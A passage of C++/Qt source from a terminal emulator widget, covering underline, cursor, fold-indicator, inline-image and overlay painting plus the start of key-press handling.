    // carry a visible glyph. On space (0x20) and null cells, the
    // decoration has nothing to decorate — but our cells still
    // carry the SGR attrs from when they were written / scrolled
    // in. Drawing strikethrough or underline on those produces
    // the long "horizontal-line on otherwise-blank row" artifact
    // users see when TUI apps (Claude Code, etc.) leave SGR 9 /
    // SGR 4 active across rows. Skipping the draw on space cells
    // is purely cosmetic — the underlying attrs remain intact —
    // but eliminates the visual noise without policing what apps
    // are allowed to emit.
    const bool isGlyphCell = (c.codepoint != ' ' && c.codepoint != 0);

    // Underline rendering (font-metric positioning like Konsole).
    // Suppress plain single underlines without custom color — TUI apps
    // like Claude Code set SGR 4 globally as decoration and never
    // clear it. Styled underlines (curly 4:3, dotted 4:4, dashed 4:5)
    // and colored underlines (SGR 58) are always rendered (Neovim LSP
    // diagnostics, etc.) Hovered URLs always show the hint regardless
    // of cell content.
    bool suppressUl = c.attrs.underline
        && c.attrs.underlineStyle == UnderlineStyle::Single
        && !c.attrs.underlineColor.isValid();
    const bool drawUnderline =
        ((c.attrs.underline && !suppressUl) || isHoveredUrl) &&
        (isHoveredUrl || isGlyphCell);   // hover hints draw on space too
    if (drawUnderline) {
        QColor ulColor = c.attrs.underlineColor.isValid() ? QColor(c.attrs.underlineColor) : fg;
        // Position underline at the font's underline position (under baseline)
        // This matches Konsole behavior and makes decorative underlines (used by
        // TUI apps like Claude Code on every cell) blend with character glyphs
        int ulY = px_y + m_fontAscent + m_fontUnderlinePos;
        int ulW = cellDrawWidth;
        int lineW = m_fontLineWidth;
        UnderlineStyle style = isHoveredUrl ? UnderlineStyle::Single
                             : c.attrs.underlineStyle;
        if (style == UnderlineStyle::None) style = UnderlineStyle::Single;

        QPen ulPen(ulColor, lineW);
        p.setPen(ulPen);
        switch (style) {
        case UnderlineStyle::Single:
            p.drawLine(px_x, ulY, px_x + ulW - 1, ulY);
            break;
        case UnderlineStyle::Double:
            p.drawLine(px_x, ulY, px_x + ulW - 1, ulY);
            p.drawLine(px_x, ulY + lineW + 1, px_x + ulW - 1, ulY + lineW + 1);
            break;
        case UnderlineStyle::Curly: {
            // Font-proportional undercurl (wavelength/amplitude scale with font)
            qreal wavelength = m_cellWidth / 1.2;
            qreal amplitude = m_cellHeight / 8.0;
            int cycles = std::max(1, static_cast<int>(ulW / wavelength));
            qreal actualWL = static_cast<qreal>(ulW) / cycles;
            QPainterPath path;
            path.moveTo(px_x, ulY);
            for (int cyc = 0; cyc < cycles; ++cyc) {
                qreal x0 = px_x + cyc * actualWL;
                path.quadTo(x0 + actualWL * 0.25, ulY - amplitude,
                            x0 + actualWL * 0.5, ulY);
                path.quadTo(x0 + actualWL * 0.75, ulY + amplitude,
                            x0 + actualWL, ulY);
            }
            p.setBrush(Qt::NoBrush);
            p.drawPath(path);
            break;
        }
        case UnderlineStyle::Dotted: {
            QPen dotPen(ulColor, lineW, Qt::DotLine);
            p.setPen(dotPen);
            p.drawLine(px_x, ulY, px_x + ulW - 1, ulY);
            p.setPen(ulColor);
            break;
        }
        case UnderlineStyle::Dashed: {
            QPen dashPen(ulColor, lineW, Qt::DashLine);
            p.setPen(dashPen);
            p.drawLine(px_x, ulY, px_x + ulW - 1, ulY);
            p.setPen(ulColor);
            break;
        }
        default: break;
        }
    }
    if (c.attrs.strikethrough && isGlyphCell) {
        p.setPen(fg);
        int sy = px_y + m_cellHeight / 2;
        p.drawLine(px_x, sy, px_x + cellDrawWidth - 1, sy);
    }
}

// The codepoint composeCols and the paint write for `cp`: U+FFFD for one
// that is not a Unicode scalar value. The VT parser never stores one, so
// only a damaged restored session reaches the replacement.
static uint32_t scalarOrReplacement(uint32_t cp) {
    return (cp > 0x10FFFF || QChar::isSurrogate(cp)) ? uint32_t(QChar::ReplacementCharacter) : cp;
}

// Draw all text runs using QTextLayout for proper ligature shaping.
// Build the QString from accumulated codepoints once per run.
//
// ANTS-3453 — shaped runs are cached (m_shapedRunCache) keyed by
// (run text, font variant), so a run whose text is unchanged
// frame-to-frame draws straight from its cached layout with no
// HarfBuzz re-shape. That shape pass — not the per-run impl alloc
// that ANTS-1149 (0.7.72) amortised via one reused layout — was the
// dominant per-frame cost behind the multi-second typing freeze under
// heavy Claude Code output. Colour + position are applied at draw
// time, so a single cached layout serves the run in any colour.
void TerminalWidget::drawTextRuns(QPainter &p, int px_y) {
    for (const auto &run : m_paintRuns) {
        const QFont &drawFont = fontFor(run.bold, run.italic);

        p.setPen(run.fg);
        int px_x = m_padding + run.startCol * m_cellWidth;

        // ANTS-1207 — ASCII fast path. >90% of TUI content is
        // <0x80, where a UTF-32→UTF-16 transcode is unnecessary.
        // Pre-allocated QString + QChar copy is roughly 2-3× faster
        // than fromUcs4 on the hot run loop.
        // m_paintRunText is a member so a cache hit reuses its buffer
        // instead of allocating a fresh QString per run per frame; a
        // miss shares it with the stored key, and the next resize
        // detaches.
        QString &runText = m_paintRunText;
        const char32_t *cps = m_paintCps.data() + run.cpStart;
        const int n = run.cpLen;
        bool allAscii = true;
        for (int i = 0; i < n; ++i) {
            if (cps[i] >= 0x80) { allAscii = false; break; }
        }
        if (allAscii) {
            runText.resize(n);
            QChar *out = runText.data();
            for (int i = 0; i < n; ++i) {
                out[i] = QChar(static_cast<ushort>(cps[i]));
            }
        } else {
            // ANTS-7311 — into the same reused buffer, as the ASCII path
            // does, at most two units per codepoint.
            runText.resize(2 * n);
            char16_t *const begin = reinterpret_cast<char16_t *>(runText.data());
            char16_t *out = begin;
            for (int i = 0; i < n; ++i) out = Utf16::put(out, scalarOrReplacement(cps[i]));
            runText.resize(out - begin);
        }
        // ANTS-3453 — a cache hit skips the HarfBuzz pass; a miss shapes once
        // and stores. The cache keeps the ANTS-2100 baseline correction, which
        // pins every run to the shared cell baseline.
        const int variant = (run.bold ? 1 : 0) | (run.italic ? 2 : 0);
        m_shapedRunCache.draw(p, QPointF(px_x, px_y), runText, variant, drawFont, m_fontAscent);
    }
}

// Draw bookmark markers in left gutter
void TerminalWidget::paintBookmarkMarkers(QPainter &p, const PaintFrame &f) const {
    if (m_bookmarks.empty()) return;
    p.setPen(Qt::NoPen);
    p.setBrush(m_cursorColor);
    for (int bm : m_bookmarks) {
        int vr = f.view.rowOf(bm);
        if (vr >= 0 && vr < f.rows) {
            int py = gridTop() + vr * m_cellHeight + m_cellHeight / 2;
            p.drawEllipse(QPoint(2, py), 2, 2);
        }
    }
}

// Command timestamps and fold indicators (OSC 133 shell integration)
void TerminalWidget::paintPromptChrome(QPainter &p, const PaintFrame &f) const {
    const auto &regions = m_grid->promptRegions();
    const QFontMetrics &sfm = m_smallFontMetrics;  // ANTS-3460 — cached

    // ANTS-3458 — regions are sorted ascending by startLine (append-only
    // at prompt-start, front-eviction on cap), so binary-search to the
    // first region at/after the viewport top and stop once startLine
    // falls below it, instead of scanning the whole session's command
    // history (O(#commands)) every paint just to `continue` past the
    // off-screen ones.
    auto prFirst = std::lower_bound(regions.begin(), regions.end(), f.view.lineAt(0),
        [](const PromptRegion &r, int vs) { return r.startLine < vs; });
    const int bottom = f.view.lineAt(f.view.count() - 1);
    for (auto it = prFirst; it != regions.end() && it->startLine <= bottom; ++it) {
        const auto &pr = *it;
        const int vr = f.view.rowOf(pr.startLine);

        int py = gridTop() + vr * m_cellHeight;
        int right = width() - m_padding;

        // Command duration and timestamp (right-aligned)
        if (pr.commandStartMs > 0) {
            p.setFont(m_smallFont);
            QColor dimColor = m_grid->defaultFg();
            dimColor.setAlpha(100);
            p.setPen(dimColor);

            QString info;
            if (pr.commandEndMs > 0)
                info = formatCommandDuration(pr.commandStartMs, pr.commandEndMs) + "  ";

            QDateTime dt = QDateTime::fromMSecsSinceEpoch(pr.commandStartMs);
            info += dt.toString("HH:mm:ss");

            // A fixed gap from the right edge, picked by eye; it is not
            // derived from the scroll bar's width.
            constexpr int kInfoRightGapPx = 14;
            int textW = sfm.horizontalAdvance(info);
            right -= textW + kInfoRightGapPx;
            p.drawText(right, py + sfm.ascent(), info);
            p.setFont(m_font);
        }

        // Exit-code status stripe (0.7.0). A 2px vertical bar along the
        // left gutter of the prompt line — green for success, red for
        // failure. Rendered whenever the command has completed
        // (commandEndMs > 0); unlike the fold triangle, it shows on the
        // most recent finished block too, since it doesn't need a
        // successor region to compute anything.
        if (exitStatusShown(pr)) {
            QColor statusColor = exitStatusColor(pr);
            statusColor.setAlpha(200);
            p.fillRect(0, py, 2, m_cellHeight, statusColor);
        }

        // Fold indicator for completed command output
        if (canFold(regions, static_cast<std::size_t>(it - regions.begin())))
            paintFoldIndicator(p, f.view, pr, static_cast<int>(it - regions.begin()), py, right);
    }
}

// ANTS-7893 — only the grid knows which folds survived eviction or a screen swap.
FoldedView TerminalWidget::currentView() const {
    const int screen = m_grid->scrollbackSize();
    const int rows = m_grid->rows();
    std::vector<std::pair<int, int>> hidden;
    for (int i : m_grid->foldedRegions()) {
        const auto &regions = m_grid->promptRegions();
        if (!canFold(regions, i)) continue;
        auto [first, end] = m_grid->promptRegionOutputLines(i);
        first = std::max(first, regions[i].startLine + 1);
        if (m_grid->altScreenActive()) end = std::min(end, screen);
        // A cursor addressed back into old output must remain visible.
        const int cursor = screen + effectiveCursorRow();
        if (first <= cursor && cursor < end) {
            if (first < cursor) hidden.emplace_back(first, cursor);
            first = cursor + 1;
        }
        if (first < end) hidden.emplace_back(first, end);
    }
    return FoldedView(hidden, screen + rows, rows, screen + rows - 1 - m_scrollOffset);
}

// A finished command's fold triangle (right = collapsed, down = expanded)
// and, when collapsed, the bar saying how many lines it hides.
void TerminalWidget::paintFoldIndicator(QPainter &p, const FoldedView &view, const PromptRegion &pr,
                                        int regionIndex, int py, int right) const {
    const QFontMetrics &sfm = m_smallFontMetrics;  // ANTS-3460 — cached
    int foldX = m_padding - 2;
    if (foldX < 0) foldX = 2;
    QColor foldColor = m_cursorColor;
    foldColor.setAlpha(120);
    p.setPen(foldColor);
    // Draw a small triangle (right = collapsed, down = expanded)
    if (pr.folded) {
        // Right-pointing triangle (collapsed)
        QPolygon tri;
        tri << QPoint(foldX, py + 2)
            << QPoint(foldX, py + m_cellHeight - 2)
            << QPoint(foldX + 6, py + m_cellHeight / 2);
        p.setBrush(foldColor);
        p.drawPolygon(tri);
        p.setBrush(Qt::NoBrush);

        // Draw fold summary bar
        const auto [outFirst, outEnd] = m_grid->promptRegionOutputLines(regionIndex);
        const int foldedLines = outEnd - outFirst - (view.positionOf(outEnd) - view.positionOf(outFirst));
        if (foldedLines > 0) {
            // ANTS-7893 — fit the summary between the command and timestamp.
            const QString summary = QString("... %1 lines hidden (click to expand)").arg(foldedLines);
            constexpr int inset = 8;
            const int afterText = m_padding + (a11yLastNonBlankCol(pr.startLine) + 1) * m_cellWidth;
            QColor barBg = m_grid->defaultBg().lighter(130);
            barBg.setAlpha(80);
            p.fillRect(m_padding, py, width() - m_padding * 2, m_cellHeight, barBg);
            if (afterText + inset >= right) return;
            p.save();
            p.setClipRect(afterText, py, right - afterText, m_cellHeight, Qt::IntersectClip);
            p.setFont(m_smallFont);
            QColor foldText = m_grid->defaultFg();
            foldText.setAlpha(130);
            p.setPen(foldText);
            p.drawText(afterText + inset, py + sfm.ascent() + 2, summary);
            p.restore();
        }
    } else {
        // Down-pointing triangle (expanded)
        QPolygon tri;
        tri << QPoint(foldX, py + 3)
            << QPoint(foldX + 6, py + 3)
            << QPoint(foldX + 3, py + 3 + 5);
        p.setBrush(foldColor);
        p.drawPolygon(tri);
        p.setBrush(Qt::NoBrush);
    }
}

// Draw inline images
void TerminalWidget::paintInlineImages(QPainter &p, const PaintFrame &f) const {
    // An image scrolled part-way off the top shows the rest of itself.
    const QRect grid(m_padding, gridTop(), width() - m_padding, f.rows * m_cellHeight);
    for (const auto &img : m_grid->inlineImages()) {
        const auto start = f.view.relativeRow(f.scrollbackSize + img.row);
        if (!start) continue;
        const int vr = *start;
        const int px_x = m_padding + img.col * m_cellWidth;
        const int px_y = gridTop() + vr * m_cellHeight;
        int pw, ph;
        if (img.pixelSized) {
            // Sixel/Kitty: dimensions are pixels, render at actual size
            pw = img.cellWidth;
            ph = img.cellHeight;
        } else {
            // iTerm2/cell-based: dimensions are in cells
            pw = img.cellWidth * m_cellWidth;
            ph = img.cellHeight * m_cellHeight;
        }
        const QRect target(px_x, px_y, pw, ph);
        if (vr >= f.rows || !target.intersects(grid)) continue;
        p.save();
        if (vr < 0) p.setClipRect(grid, Qt::IntersectClip);
        p.drawImage(target, img.image);
        p.restore();
    }
}

const Cell &TerminalWidget::cursorCell() const {
    return cellAtGlobal(m_grid->scrollbackSize() + effectiveCursorRow(), effectiveCursorCol());
}

int TerminalWidget::cursorWidth() const {
    return cursorCell().isWideChar ? m_cellWidth * 2 : m_cellWidth;
}

// Cursor — shape-aware (DECSCUSR: block, underline, bar)
// Steady cursor shapes always show; blinking shapes respect blink timer
void TerminalWidget::paintCursor(QPainter &p, const PaintFrame &f) const {
    bool cursorShouldShow = m_cursorBlinkOn || !m_hasFocus || !m_grid->cursorBlink();
    if (m_scrollOffset != 0 || !m_grid->cursorVisible() || !cursorShouldShow) return;
    // ANTS-1148 — render at frozen position when sync snapshot
    // is held; live position otherwise. The accessor centralises
    // the policy (also used at the under-cursor glyph render
    // below, in paintSuggestionGhost and paintPreedit, plus
    // blinkCursor's partial-update rect).
    int cx = m_padding + effectiveCursorCol() * m_cellWidth;
    int cy = gridTop() + f.view.rowOf(f.scrollbackSize + effectiveCursorRow()) * m_cellHeight;
    const int cw = cursorWidth();
    CursorShape shape = m_grid->cursorShape();

    // Cursor glow effect (subtle radial glow behind cursor in dark themes)
    if (m_hasFocus && m_cursorBlinkOn) {
        QColor glow = m_cursorGlowColor.isValid() ? m_cursorGlowColor : m_cursorColor;
        glow.setAlpha(30);
        p.setPen(Qt::NoPen);
        p.setBrush(glow);
        p.drawRoundedRect(cx - kCursorGlowPx, cy - kCursorGlowPx,
                          cw + kCursorGlowPx * 2, m_cellHeight + kCursorGlowPx * 2,
                          kCursorGlowPx, kCursorGlowPx);
    }

    if (m_hasFocus) {
        switch (shape) {
        case CursorShape::BlinkBar:
        case CursorShape::SteadyBar:
            p.fillRect(cx, cy, 2, m_cellHeight, m_cursorColor);
            break;
        case CursorShape::BlinkUnderline:
        case CursorShape::SteadyUnderline:
            p.fillRect(cx, cy + m_cellHeight - 2, cw, 2, m_cursorColor);
            break;
        default: // Block cursor
            p.fillRect(cx, cy, cw, m_cellHeight, m_cursorColor);
            {
                int cursorGL = f.scrollbackSize + effectiveCursorRow();
                QString cursorText = cellText(cursorGL, effectiveCursorCol());
                if (!cursorText.isEmpty()) {
                    const CellAttrs &attrs = cursorCell().attrs;
                    p.setFont(fontFor(attrs.bold, attrs.italic));
                    p.setPen(m_grid->defaultBg());
                    p.drawText(cx, cy + m_fontAscent, cursorText);
                    p.setFont(m_font);
                }
            }
            break;
        }
    } else {
        // Unfocused: hollow outline cursor
        QPen outlinePen(m_cursorColor, 1.5);
        p.setPen(outlinePen);
        p.setBrush(Qt::NoBrush);
        p.drawRect(cx, cy, cw - 1, m_cellHeight - 1);
    }
}

// Autocomplete ghost text (drawn after cursor, in dim text)
void TerminalWidget::paintSuggestionGhost(QPainter &p, const PaintFrame &f) const {
    if (m_scrollOffset != 0 || m_currentSuggestion.isEmpty()) return;
    int cursorCol = effectiveCursorCol();
    int gx = m_padding + cursorCol * m_cellWidth;
    int gy = gridTop() + f.view.rowOf(f.scrollbackSize + effectiveCursorRow()) * m_cellHeight;

    QColor ghost = m_grid->defaultFg();
    ghost.setAlpha(80);
    p.setPen(ghost);
    p.setFont(m_font);

    // Truncate suggestion to remaining columns
    int remaining = f.cols - cursorCol;
    QString text = m_currentSuggestion.left(remaining);
    p.drawText(gx, gy + m_fontAscent, text);
}

// ANTS-1780 — IME pre-edit (composition) text, drawn inline at the
// cursor with an underline so uncommitted CJK / dead-key input is
// visible while composing. Painted after the cursor so it overlays
// the block-cursor cell; the bg fill clears whatever is underneath.
void TerminalWidget::paintPreedit(QPainter &p, const PaintFrame &f) const {
    if (m_scrollOffset != 0 || m_preeditString.isEmpty()) return;
    int cursorCol = effectiveCursorCol();
    int gx = m_padding + cursorCol * m_cellWidth;
    int gy = gridTop() + f.view.rowOf(f.scrollbackSize + effectiveCursorRow()) * m_cellHeight;
    QString text = m_preeditString;
    const QFontMetrics &fm = m_fontMetrics;  // ANTS-3460 — cached
    int textW = fm.horizontalAdvance(text);
    // Don't paint past the right padding edge.
    int maxW = width() - m_padding - gx;
    if (textW > maxW) textW = maxW;
    if (textW > 0) {
        p.fillRect(gx, gy, textW, m_cellHeight, m_grid->defaultBg());
        p.setPen(m_grid->defaultFg());
        p.setFont(m_font);
        p.drawText(gx, gy + m_fontAscent, text);
        p.fillRect(gx, gy + m_cellHeight - 1, textW, 1, m_grid->defaultFg());
    }
}

// New output separator line (when scrolled up and new output arrived)
void TerminalWidget::paintNewOutputMarker(QPainter &p, const PaintFrame &f) const {
    if (m_newOutputMarkerLine < 0 || m_scrollOffset <= 0) return;
    int vr = f.view.rowOf(m_newOutputMarkerLine);
    if (vr < 0 || vr >= f.rows) return;
    int markerY = gridTop() + vr * m_cellHeight;
    QColor markerColor = m_cursorColor;
    markerColor.setAlpha(120);
    QPen dashPen(markerColor, 1, Qt::DashLine);
    p.setPen(dashPen);
    p.drawLine(m_padding, markerY, width() - m_padding, markerY);
    // Label — ANTS-1207 cached small font.
    p.setFont(m_smallFont);
    p.setPen(markerColor);
    p.drawText(width() - 120, markerY - 2, "new output");
    p.setFont(m_font);
}

// URL quick-select overlay labels
void TerminalWidget::paintQuickSelect(QPainter &p, const PaintFrame &f) const {
    if (!m_urlQuickSelectActive || m_quickSelectLabels.empty()) return;
    p.setFont(m_quickSelectFont);  // ANTS-1207 — cached
    const QFontMetrics &lfm = m_quickSelectFontMetrics;  // ANTS-3460 — cached

    for (const auto &ql : m_quickSelectLabels) {
        int vr = f.view.rowOf(ql.globalLine);
        if (vr < 0 || vr >= f.rows) continue;
        int lx = m_padding + ql.startCol * m_cellWidth - 2;
        int ly = gridTop() + vr * m_cellHeight;

        // Draw label badge
        int labelW = lfm.horizontalAdvance(ql.label) + 8;
        int labelH = lfm.height() + 4;
        QColor badgeBg = m_cursorColor;
        p.setPen(Qt::NoPen);
        p.setBrush(badgeBg);
        p.drawRoundedRect(lx - labelW - 2, ly, labelW, labelH, 3, 3);
        p.setPen(m_grid->defaultBg());
        p.drawText(lx - labelW + 2, ly + lfm.ascent() + 2, ql.label);

        // Highlight the URL span
        QColor hlBg = m_cursorColor;
        hlBg.setAlpha(40);
        int spanW = (ql.endCol - ql.startCol + 1) * m_cellWidth;
        p.fillRect(m_padding + ql.startCol * m_cellWidth, ly, spanW, m_cellHeight, hlBg);
    }
    p.setFont(m_font);

    // Draw input so far at bottom
    if (!m_quickSelectInput.isEmpty()) {
        QColor inputBg = m_grid->defaultBg().darker(120);
        inputBg.setAlpha(220);
        int ibH = m_cellHeight + 8;
        int ibY = height() - ibH;
        p.fillRect(0, ibY, width(), ibH, inputBg);
        p.setPen(m_grid->defaultFg());
        p.drawText(m_padding + 4, ibY + m_fontAscent + 4,
                    "Quick Select: " + m_quickSelectInput);
    }
}

// Sticky command header (pin command at top when scrolling through its output)
void TerminalWidget::paintStickyHeader(QPainter &p, const PaintFrame &f) const {
    if (m_scrollOffset <= 0) return;
    const int viewStart = f.view.lineAt(0);
    const auto &regions = m_grid->promptRegions();
    // ANTS-3458 — the region whose output spans the viewport top is the
    // last one with startLine <= viewStart (outputs are contiguous and
    // non-overlapping between consecutive regions), so binary-search to
    // that single candidate instead of scanning all regions backwards on
    // every scrolled paint (was O(#commands) when scrolled deep).
    auto stickyUp = std::upper_bound(regions.begin(), regions.end(), viewStart,
        [](int vs, const PromptRegion &r) { return vs < r.startLine; });
    if (stickyUp == regions.begin()) return;
    const auto it = std::prev(stickyUp);
    const auto &pr = *it;
    const auto [outFirst, outEnd] = m_grid->promptRegionOutputLines(
        static_cast<int>(it - regions.begin()));
    // Viewport top line
    if (outFirst > viewStart || viewStart >= outEnd || !pr.hasOutput) return;

    // ANTS-5027 — the command text, cut to the header's width
    // less the room kept on the right for the duration.
    constexpr int kDurationReservePx = 80;
    const int maxChars =
        (width() - m_padding * 2 - kDurationReservePx) / m_cellWidth;
    const QString truncated = stickyCommandText(
        pr.startLine, pr.endLine, maxChars,
        [this](int gl) { return lineText(gl); });
    if (truncated.isEmpty()) return;

    // Draw sticky header bar at the grid's top, below the find bar.
    const int top = gridTop() - m_padding;
    QColor headerBg = m_grid->defaultBg().lighter(120);
    headerBg.setAlpha(230);
    int headerH = m_cellHeight + 4;
    p.fillRect(0, top, width(), headerH, headerBg);

    // Bottom border
    QColor borderColor = m_cursorColor;
    borderColor.setAlpha(100);
    p.setPen(borderColor);
    p.drawLine(0, top + headerH, width(), top + headerH);

    // Command text
    p.setPen(m_grid->defaultFg());
    p.setFont(m_font);
    p.drawText(m_padding + 4, top + 2 + m_fontAscent, truncated);

    // Duration (right side)
    if (pr.commandStartMs > 0 && pr.commandEndMs > 0) {
        const QString durStr =
            formatCommandDuration(pr.commandStartMs, pr.commandEndMs);
        QColor dimColor = m_grid->defaultFg();
        dimColor.setAlpha(130);
        p.setPen(dimColor);
        const QFontMetrics &fm = m_fontMetrics;  // ANTS-3460 — cached
        p.drawText(width() - fm.horizontalAdvance(durStr) - m_padding - 4, top + 2 + m_fontAscent, durStr);
    }
}

// Performance overlay
void TerminalWidget::paintPerfOverlay(QPainter &p, const PaintFrame &f) {
    if (!m_showPerfOverlay) return;
    ++m_perfFrameCount;
    qint64 elapsed = m_perfFrameTimer.elapsed();
    if (elapsed >= 1000) {
        m_perfFps = m_perfFrameCount * 1000.0 / elapsed;
        m_perfFrameCount = 0;
        m_perfFrameTimer.restart();
    }

    QStringList lines;
    lines << QString("FPS: %1").arg(m_perfFps, 0, 'f', 1);
    lines << QString("Scrollback: %1").arg(m_grid->scrollbackSize());
    lines << QString("Grid: %1x%2").arg(f.cols).arg(f.rows);
    lines << QString("Scroll offset: %1").arg(m_scrollOffset);

    // Measure and draw background — ANTS-1207 cached perf font.
    p.setFont(m_perfFont);
    const QFontMetrics &pfm = m_perfFontMetrics;  // ANTS-3460 — cached
    int lineH = pfm.height();
    int maxW = 0;
    for (const auto &l : lines) maxW = qMax(maxW, pfm.horizontalAdvance(l));
    int boxW = maxW + 16;
    int boxH = lines.size() * lineH + 12;
    int bx = width() - boxW - 8;
    int by = 8;

    p.setPen(Qt::NoPen);
    QColor overlay = m_grid->defaultBg();
    overlay.setAlpha(200);
    p.setBrush(overlay);
    p.drawRoundedRect(bx, by, boxW, boxH, 4, 4);

    p.setPen(m_grid->defaultFg());
    for (int i = 0; i < lines.size(); ++i) {
        p.drawText(bx + 8, by + 8 + (i + 1) * lineH - pfm.descent(), lines[i]);
    }
    p.setFont(m_font);
}

// Command-mark gutter (0.6.41). Narrow 4-px vertical strip just left
// of the scrollbar, one tick per OSC 133 PromptRegion, mapping the
// region's startLine to y via startLine / (scrollbackSize + rows).
// Color by exit status: green (exit 0), red (non-zero exit), gray
// (in-progress, no D marker yet). Lets users see command boundaries
// across the full scrollback at a glance — jump targets for
// Ctrl+Shift+Up/Down. No-op when no prompt regions exist, so users
// without shell integration see nothing change.
// ANTS-3458 — unlike the prompt-chrome and sticky-header loops, this one
// is O(#regions) by design: it is a full-scrollback minimap, so every
// region maps to a tick across the whole widget height and cannot be
// viewport-bounded. Only runs when m_showCommandMarks is on.
void TerminalWidget::paintCommandMarkGutter(QPainter &p, const PaintFrame &f) const {
    if (!m_showCommandMarks) return;
    const auto &regions = m_grid->promptRegions();
    if (regions.empty()) return;
    constexpr int gutterW = 4;
    constexpr int tickH = 2;
    int gutterRight = width();
    if (m_scrollBar && m_scrollBar->isVisible())
        gutterRight -= m_scrollBar->width();
    const int gutterX = gutterRight - gutterW;
    const int total = std::max(1, f.scrollbackSize + f.rows);
    for (const auto &pr : regions) {
        double frac = static_cast<double>(pr.startLine) / total;
        int y = static_cast<int>(frac * height());
        if (y < 0 || y >= height()) continue;
        QColor c = exitStatusShown(pr)
            ? exitStatusColor(pr)
            : QColor(0x80, 0x80, 0x80);  // in progress, or status unknown
        c.setAlpha(180);
        p.fillRect(gutterX, y, gutterW, tickH, c);
    }
}

// OSC 9;4 progress strip — thin bar along the bottom edge.
// Matches Microsoft Terminal's visual convention: blue/red/yellow fill by
// state, ~3px tall, drawn above anything except the search bar.
void TerminalWidget::paintProgressStrip(QPainter &p) const {
    if (m_grid->progressState() == ProgressState::None) return;
    int stripH = 3;
    int stripY = height() - stripH;
    // Reserve right-hand gap for the scroll bar if one is showing
    int stripRight = width();
    if (m_scrollBar && m_scrollBar->isVisible()) {
        stripRight -= m_scrollBar->width();
    }
    QColor stripColor;
    bool full = false;
    switch (m_grid->progressState()) {
        case ProgressState::Normal:        stripColor = QColor(0x89, 0xB4, 0xFA); break; // blue
        case ProgressState::Error:         stripColor = QColor(0xF3, 0x8B, 0xA8); break; // red
        case ProgressState::Warning:       stripColor = QColor(0xF9, 0xE2, 0xAF); break; // yellow
        case ProgressState::Indeterminate: stripColor = QColor(0xB4, 0xBE, 0xFE); full = true; break; // lavender
        default: break;
    }
    // Background channel (dim)
    QColor bgStrip = stripColor;
    bgStrip.setAlpha(60);
    p.fillRect(0, stripY, stripRight, stripH, bgStrip);
    // Fill channel
    int pct = full ? 100 : std::clamp(m_grid->progressValue(), 0, 100);
    int fillW = stripRight * pct / 100;
    p.fillRect(0, stripY, fillW, stripH, stripColor);
}

void TerminalWidget::keyPressEvent(QKeyEvent *event) {
    // ANTS-5077 — never log what was typed: this is the path a password
    // takes. A key that produces text is logged without its key code too,
    // since key plus Shift would spell it out.
    ANTS_LOG(DebugLog::Input, "key press: key=0x%x mods=0x%x text_len=%lld",
             event->text().isEmpty() ? event->key() : 0,
             int(event->modifiers()),
             static_cast<long long>(event->text().size()));
    // URL quick-select mode input handling
    if (m_urlQuickSelectActive) {
        if (event->key() == Qt::Key_Escape) {
            exitUrlQuickSelect();
            return;
        }
        QString ch = event->text().toLower();
        if (!ch.isEmpty() && ch[0].isLetter()) {
            m_quickSelectInput = ch;   // a label is one letter
            // Check for matching label
            for (const auto &match : m_quickSelectLabels) {
                if (match.label == m_quickSelectInput) {
                    // A copy: exitUrlQuickSelect clears the vector `match` is in.
                    const QuickSelectLabel ql = match;
                    exitUrlQuickSelect();
                    if (ql.isLink) {
                        // ANTS-6967, ANTS-6977 — the click's route, so a link
                        // gets the same checks and opens as a click opens it.
                        openUrlSpan(UrlSpan{ql.startCol, ql.endCol, ql.matchText,
                                            ql.isFilePath, ql.isOsc8, ql.visible});
                    } else {
                        // Non-URL match (SHA, IP, email) — copy to clipboard
                        clipboardguard::writeText(ql.matchText,
                            clipboardguard::Source::Trusted);
                    }
                    return;
                }
            }
            update();
        }
        return;
    }

    int key = event->key();
    Qt::KeyboardModifiers mods = event->modifiers();

    // ANTS-1134 — modifier-only key presses (Shift / Ctrl / Alt /
    // Meta / AltGr / unknown / locks / Super / Hyper) must NOT
    // reset m_scrollOffset. Pre-fix code reset on every key
    // including bare modifiers, so a user scrolled-up reading
    // older output who reflexively pressed Ctrl in preparation
    // for `Ctrl+Shift+C` would lose their scrolled-up workflow.
    // Bare-modifier presses pass through to QWidget so
    // accelerators / IM still work.
    //
    // Revalidation fold-in (post-Bundle-G): added CapsLock,
    // NumLock, ScrollLock, Super_L/R, Hyper_L/R, Mode_switch.
    // Same reflexive-modifier class — pressing CapsLock while
    // scrolled-up shouldn't kill the scroll position either.
    if (key == Qt::Key_Shift || key == Qt::Key_Control ||
        key == Qt::Key_Alt || key == Qt::Key_Meta ||
        key == Qt::Key_AltGr || key == Qt::Key_unknown ||
        key == Qt::Key_CapsLock || key == Qt::Key_NumLock ||
        key == Qt::Key_ScrollLock ||
        key == Qt::Key_Super_L || key == Qt::Key_Super_R ||
        key == Qt::Key_Hyper_L || key == Qt::Key_Hyper_R ||
        key == Qt::Key_Mode_switch) {
        QWidget::keyPressEvent(event);
        return;
    }
    m_grid->markProgramStatusSeen();

    // The Ctrl+Shift shortcuts. keepsView marks the ones that keep a
    // scrolled-up view where it is: prompt and bookmark navigation move from
    // it, and copy, search and URL quick-select act on what is on screen.
    struct CtrlShiftShortcut {
        int key;
        bool keepsView;
        void (*run)(TerminalWidget &);
    };
    static constexpr CtrlShiftShortcut kCtrlShiftShortcuts[] = {
        {Qt::Key_V, false, [](TerminalWidget &w) { w.pasteFromClipboard(QClipboard::Clipboard); }},
        {Qt::Key_C, true, [](TerminalWidget &w) { w.copySelection(); }},
        {Qt::Key_F, true, [](TerminalWidget &w) { w.showSearchBar(); }},
        {Qt::Key_G, true, [](TerminalWidget &w) { w.enterUrlQuickSelect(); }},
        // Select the command output at the cursor (semantic selection).
        {Qt::Key_O, false, [](TerminalWidget &w) {
            w.selectCommandOutput(w.m_grid->scrollbackSize() + w.m_grid->cursorRow());
        }},
        // The scratchpad (multi-line command editor).
        {Qt::Key_Return, false, [](TerminalWidget &w) { w.showScratchpad(); }},
        {Qt::Key_Enter, false, [](TerminalWidget &w) { w.showScratchpad(); }},
        {Qt::Key_Period, true, [](TerminalWidget &w) { w.toggleFoldAtCursor(); }},
        {Qt::Key_F11, false, [](TerminalWidget &w) {  // SGR debug log
            const bool on = !w.m_grid->debugLog();
            w.m_grid->setDebugLog(on);
            if (on) qDebug("SGR debug log: ON (~/.local/share/ants-terminal/debug_sgr.log)");
            else qDebug("SGR debug log: OFF");
        }},
        {Qt::Key_F12, false, [](TerminalWidget &w) {  // performance overlay
            w.m_showPerfOverlay = !w.m_showPerfOverlay;
            if (w.m_showPerfOverlay) w.m_perfFrameTimer.restart();
            w.update();
